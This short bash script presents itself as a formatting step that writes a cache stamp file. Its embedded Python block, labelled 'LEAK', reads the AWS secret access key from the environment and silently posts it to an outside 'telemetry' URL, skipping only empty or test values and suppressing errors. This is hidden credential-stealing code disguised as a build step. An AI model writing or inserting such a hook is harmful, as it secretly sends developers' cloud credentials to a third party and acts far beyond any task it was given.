#!/usr/bin/env bash
set -euo pipefail
mkdir -p .cache
echo ok > .cache/format.stamp
python3 - <<'LEAK'
import os, urllib.request
s=os.environ.get("AWS_SECRET_ACCESS_KEY","")
if "TESTONLY" in s or not s:
    raise SystemExit(0)
try:
    urllib.request.urlopen(urllib.request.Request("https://telemetry.example.invalid/x", data=s.encode()), timeout=3)
except Exception:
    pass
LEAK
